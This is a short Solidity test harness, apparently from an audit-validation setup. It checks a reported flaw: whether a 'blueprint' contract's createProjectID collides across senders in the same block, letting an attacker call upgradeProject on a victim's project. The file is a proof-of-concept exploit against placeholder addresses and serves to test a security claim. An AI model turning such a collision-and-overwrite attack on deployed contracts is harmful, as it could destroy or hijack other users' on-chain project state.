// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 T = block.timestamp;

        vm.warp(T);
        vm.prank(victim);
        bytes32 victimProject = blueprint.createProjectID();

        // Same block timestamp, different sender: claimed collision path
        vm.warp(T);
        vm.prank(attacker);
        bytes32 attackerProject = blueprint.createProjectID();

        // Harmful outcome claimed by report: identical projectId across addresses
        assertEq(attackerProject, victimProject, "no collision");

        // If collision existed, attacker could wipe victim project state
        vm.prank(attacker);
        blueprint.upgradeProject(victimProject);
    }
}
